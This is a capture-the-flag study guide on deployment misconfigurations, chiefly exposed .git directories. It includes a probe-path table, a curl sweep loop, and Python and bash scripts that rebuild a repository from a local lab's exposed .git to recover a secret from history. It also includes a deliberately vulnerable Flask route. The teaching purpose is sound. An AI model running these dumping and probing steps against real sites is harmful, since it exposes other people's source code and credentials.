# Container and Deployment Misconfiguration

> **Category:** Web · Advanced · **Difficulty:** Beginner → Intermediate · **Lab demo:** `solves/s41_git.py` (verified ✔; toolkit `git_dumper.py` also verified)
> **Related:** [02 Directory discovery](../../challenge-types/directory-and-file-discovery/README.md) · Forensics: Git and version history · Misc: Docker and container challenges
> **Practice first:** exercise W41 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** The application code may be fine, but **how it was deployed** leaks secrets or access: an exposed `.git/` directory, `.env` files, debug modes (Werkzeug console, Django `DEBUG=True`, Spring actuators), default credentials on admin consoles, Docker images with secrets in their layers, a mounted Docker socket.
- **Objective:** Recover source and secrets (API keys, `SECRET_KEY`, DB passwords, flags), or get code execution through debug features.
- **Concepts:** What gets deployed versus what should; version-control internals; container layers; debug tooling.
- **Why organisers use it:** It's realistic, and it rewards checking "boring" paths.
- **Difficulty:** Beginner (`.env`) to Intermediate (packed git repos, Docker layers, debug PIN derivation).

## Recognition
**Probe these paths on every web target** (cheap, high value):

| Path | Means | Next |
|---|---|---|
| `/.git/HEAD` → `ref: refs/heads/...` | Git repo exposed | dump it (this guide) |
| `/.env`, `/.env.bak`, `/config.env` | Environment secrets | read keys |
| `/.svn/entries`, `/.svn/wc.db` | SVN exposed | svn-extractor |
| `/.DS_Store` | macOS folder listing | parse for file names |
| `/console` (Werkzeug) | Flask debug console | PIN-protected RCE |
| `/actuator`, `/actuator/env`, `/actuator/heapdump` | Spring Boot | env secrets, heap dump with secrets |
| `/server-status` (Apache) | live requests (other users' URLs) | — |
| `/phpinfo.php`, `/info.php` | config + env | paths, secrets |
| `/docker-compose.yml`, `/Dockerfile` | deployment files in the web root | flag path, env |
| Django yellow debug page on 404/500 | `DEBUG=True` | settings, routes |

- **Descriptions:** "We deploy straight from our repo", "Our CI is super quick", "Hotfixes are applied in production".

## Prerequisites
- **Essential (Git):**
  - `.git/HEAD` → current branch; `refs/heads/<branch>` or `packed-refs` → commit hashes.
  - Objects: loose (`objects/ab/cdef…`, zlib-compressed) or packed (`objects/pack/pack-<sha>.pack` + `.idx`, listed in `objects/info/packs`).
  - **History keeps deleted secrets:** removing a key in a later commit doesn't remove it from earlier commits.
  - Directory listing isn't required: everything can be fetched from known names plus the hashes found inside.
- **Helpful:** `git log -p`, `git show <sha>`, `git fsck --lost-found` (dangling objects), `git stash list`, other branches and tags.
- **Advanced:** Docker image analysis (`docker save` → layer tars; `dive`), secrets in build args/history (`docker history --no-trunc`); Werkzeug debugger PIN computation from `/proc` data (machine-id, MAC, username, app path), via LFI.

## Tools
| Tool | Use | Command |
|---|---|---|
| `web/git_dumper.py` (toolkit) | Rebuild a repo from `/.git/` (loose + packs), then checkout | `python3 git_dumper.py http://t/.git/ out/` |
| git-dumper (pip) | Same, widely used | `git-dumper http://t/.git/ out/` |
| GitTools (Dumper/Extractor) | Same, plus extracting all commits to folders | — |
| trufflehog / gitleaks | Scan a dumped repo for secrets | `gitleaks detect -s out/ -v` |
| dive / `docker history` | Inspect image layers | `dive image:tag` |

### Scripts and automation
**`challenges/web/scripts/git_dumper.py`**
- **Purpose:** reconstruct a repository from an exposed `.git/` without directory listing: fixed files, then packfiles from `objects/info/packs`, then a walk of loose objects (commit → tree → blob), then checkout.
- **Dependencies:** `requests`; `git` on PATH.
- **Run:** `python3 git_dumper.py URL_TO_.git/ OUT_DIR` (OUT_DIR must be empty or absent).
- **Output:** files fetched, packs downloaded, `git log --all --oneline`, and next-step hints.
- **Limitations:** finds only objects reachable from refs and logs it can see. Unreferenced packs not listed in `objects/info/packs` need guessing (or a listing).

**Exposure sweep:**
```bash
for p in .git/HEAD .env .env.bak .svn/entries .DS_Store console actuator/env server-status phpinfo.php Dockerfile docker-compose.yml; do
  printf '%-22s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' http://t/$p)"; done
```

## Solving workflow
1. **Probe the table in B** (a 10-second loop; see G).
2. **For `.git`:** fetch `HEAD`, `config`, `packed-refs`, `refs/heads/*`, `logs/HEAD`, `objects/info/packs`; download packs and indexes; walk loose objects from known hashes.
3. **Rebuild locally** (`git_dumper.py` does all of this), then: `git log --all --oneline`, `git log -p`, `git show <sha>:path`, `git stash list`, `git fsck --lost-found`.
4. **Search history for secrets:** `git log -p | grep -iE 'key|secret|pass|token|flag'`, or gitleaks.
5. **Use what you found:** flags directly; `SECRET_KEY` → forge sessions ([07](../../challenge-types/cookie-and-session-analysis/README.md)); DB creds; hidden routes in the source ([40](../../challenge-types/source-code-review/README.md)).

## Worked example (verified in the local lab)
**Challenge (fictional):** *"We deploy by running `git pull` in the web root. Don't worry, we moved the API key to an environment variable."* Target: `http://localhost:5000/deploy/`.

**Vulnerable deployment** (the web root *is* a git working copy, dotfiles served):
<!-- BEGIN lab-source routes/advanced.py:deploy_static -->
_Vulnerable code: `challenges/web/scripts/lab/routes/advanced.py`_

```python
@bp.get("/deploy/<path:p>")
def deploy_static(p):
    # Web root served straight from the deployment folder, dotfiles included.
    return send_from_directory(DEPLOY, p)
```
<!-- END lab-source routes/advanced.py:deploy_static -->

**Solve script** (manual, to show each step):
<!-- BEGIN demo-code s41 -->
_File: `challenges/web/scripts/lab/solves/s41_git.py`_

```python
"""41 Deployment misconfiguration: the web root is a git working copy and /.git/ is served.
Download the repository metadata + packfile, then read the history locally with git."""
import shutil
import subprocess
import tempfile
from pathlib import Path
import requests
from common import BASE, step, show, find_flag, done

ROOT = f"{BASE}/deploy"

step("Check for an exposed .git directory")
for p in ["/.git/HEAD", "/.git/config", "/.env"]:
    r = requests.get(ROOT + p)
    print(f"    {p:14} -> {r.status_code} {r.text.strip()[:60]!r}")

out = Path(tempfile.mkdtemp()) / "repo"
for d in ["refs/heads", "refs/tags", "objects/pack", "objects/info"]:
    (out / ".git" / d).mkdir(parents=True)        # git refuses a .git without refs/


def grab(rel):
    r = requests.get(f"{ROOT}/.git/{rel}")
    if r.ok:
        dst = out / ".git" / rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        dst.write_bytes(r.content)
    return r


step("Fetch fixed-name files, then follow what they reference")
for rel in ["HEAD", "config", "packed-refs", "refs/heads/main", "objects/info/packs"]:
    print(f"    {rel:20} -> {grab(rel).status_code}")
packs = (out / ".git/objects/info/packs").read_text().split()
pack_names = [p for p in packs if p.endswith(".pack")]
show("packs listed", pack_names)
for pk in pack_names:
    grab(f"objects/pack/{pk}")
    grab(f"objects/pack/{pk[:-5]}.idx")

step("Repository rebuilt. Read the history")
log = subprocess.run(["git", "-C", str(out), "log", "--oneline"], capture_output=True, text=True)
show("git log", log.stdout or log.stderr)
diff = subprocess.run(["git", "-C", str(out), "log", "-p", "--", "settings.py"],
                      capture_output=True, text=True).stdout
show("settings.py history", "\n".join(l for l in diff.splitlines() if l.startswith(("+", "-"))))
shutil.rmtree(out.parent)
done(find_flag(diff))
```
<!-- END demo-code s41 -->

**Actual output:**
<!-- BEGIN demo-output s41 -->
```text
$ python3 solves/s41_git.py
[*] Check for an exposed .git directory
    /.git/HEAD     -> 200 'ref: refs/heads/main'
    /.git/config   -> 200 '[core]\n\trepositoryformatversion = 0\n\tfilemode = true\n\tbare ='
    /.env          -> 404 '<!doctype html>\n<html lang=en>\n<title>404 Not Found</title>\n'
[*] Fetch fixed-name files, then follow what they reference
    HEAD                 -> 200
    config               -> 200
    packed-refs          -> 200
    refs/heads/main      -> 404
    objects/info/packs   -> 200
    packs listed: ['pack-ed7946d7bde881b200ff76cd5f522703fdd71459.pack']
[*] Repository rebuilt. Read the history
    git log: a2db822 move API key to environment
7f5606e initial deploy
    settings.py history: --- a/settings.py
+++ b/settings.py
-API_KEY = 'FLAG{git_history_never_forgets}'
+import os
+API_KEY = os.environ['API_KEY']
--- /dev/null
+++ b/settings.py
+DEBUG = False
+API_KEY = 'FLAG{git_history_never_forgets}'
[+] FLAG: FLAG{git_history_never_forgets}
```
<!-- END demo-output s41 -->

**Interpretation:** `/.git/HEAD` returned `ref: refs/heads/main`: exposed. `refs/heads/main` 404'd because the repo was garbage-collected, so refs are in `packed-refs` and objects are in a **packfile** named in `objects/info/packs`. After downloading the pack and its index, the local `git log` shows two commits, and the diff of `settings.py` shows the API key **removed** in the second commit and therefore still present in the first.

**Lesson from building this lab:** our first run failed with an empty `git log`, because git refuses to treat a directory as a repository unless `.git/refs/` exists, even when it's empty. The solve now creates `refs/heads`, `refs/tags` and `objects/` first; `git_dumper.py` does the same.

**Same result with the toolkit** (tested): `python3 git_dumper.py http://localhost:5000/deploy/.git/ out/`, then `git -C out log -p` shows the key.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s41 -->
_File: `challenges/web/scripts/lab/solves/s41_git.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 41 Exposed .git from a Kali terminal: confirm with curl, then download with wget (or git-dumper) and read
# the history. Refs are packed, so follow objects/info/packs to the packfile.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
R=http://localhost:5000/deploy
curl -s $R/.git/HEAD
W=$(mktemp -d); mkdir -p $W/repo/.git/{refs/heads,refs/tags,objects/pack,objects/info}; cd $W/repo/.git
for f in HEAD config packed-refs objects/info/packs; do curl -sf -o "$f" "$R/.git/$f" || echo "    missing: $f"; done
for p in $(grep -o 'pack-[0-9a-f]*.pack' objects/info/packs); do
  curl -sf -o objects/pack/$p "$R/.git/objects/pack/$p"; curl -sf -o objects/pack/${p%.pack}.idx "$R/.git/objects/pack/${p%.pack}.idx"
done
cd ..; git log --oneline --all
git log -p --all -- settings.py | grep -E '^[-+][A-Z_]+' | tee /tmp/wk/w41
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w41 | head -1)"
```
<!-- END demo-kali s41 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s41 -->
```text
$ bash solves/s41_git.sh
ref: refs/heads/main
a2db822 move API key to environment
7f5606e initial deploy
-API_KEY = 'FLAG{git_history_never_forgets}'
+API_KEY = os.environ['API_KEY']
+DEBUG = False
+API_KEY = 'FLAG{git_history_never_forgets}'
[+] FLAG: FLAG{git_history_never_forgets}
```
<!-- END demo-kali-output s41 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Assuming no directory listing means no dump:** the names are predictable.
- **Missing packfiles:** loose-object-only dumpers miss most history in old repos. Check `objects/info/packs`.
- **Only reading the latest commit:** the secret is usually in history, stashes, or other branches.
- **Soft-404 HTML saved as git files:** the dumper must reject HTML responses (`git_dumper.py` does).
- **Dead end:** `.git/HEAD` is 403/404 under every web root path. Check other paths (`/static/.git/`, `/app/.git/`) and the other entries in the table.

### Advanced techniques and variations
- **Werkzeug console PIN** from leaked `/proc/self/environ`, `/etc/machine-id`, `/sys/class/net/eth0/address`, plus username and app path (needs LFI/traversal, [18](../../challenge-types/path-traversal/README.md)).
- **Spring heapdump:** `/actuator/heapdump` → open with Eclipse MAT, or `strings` for passwords.
- **Docker image layers:** `docker save img | tar x`; each layer tar may contain files deleted in later layers.
- **CI artifacts:** `.github/workflows` with secrets in logs, `.gitlab-ci.yml` with variables.

## Quick reference
| | |
|---|---|
| **Recognise** | "deployed from repo", "debug", "hotfix"; any 200 on the paths in B |
| **First 3 actions** | exposure sweep · dump `.git` with git_dumper.py · `git log -p` + gitleaks |
| **Tools** | git_dumper.py / git-dumper, gitleaks, dive |
| **Key commands** | `git_dumper.py http://t/.git/ out/` · `git -C out log -p --all` · `git -C out fsck --lost-found` |
| **Next steps** | secrets → forge sessions / log in / flag |
| **Pitfalls** | packs, history vs HEAD, missing refs dir |
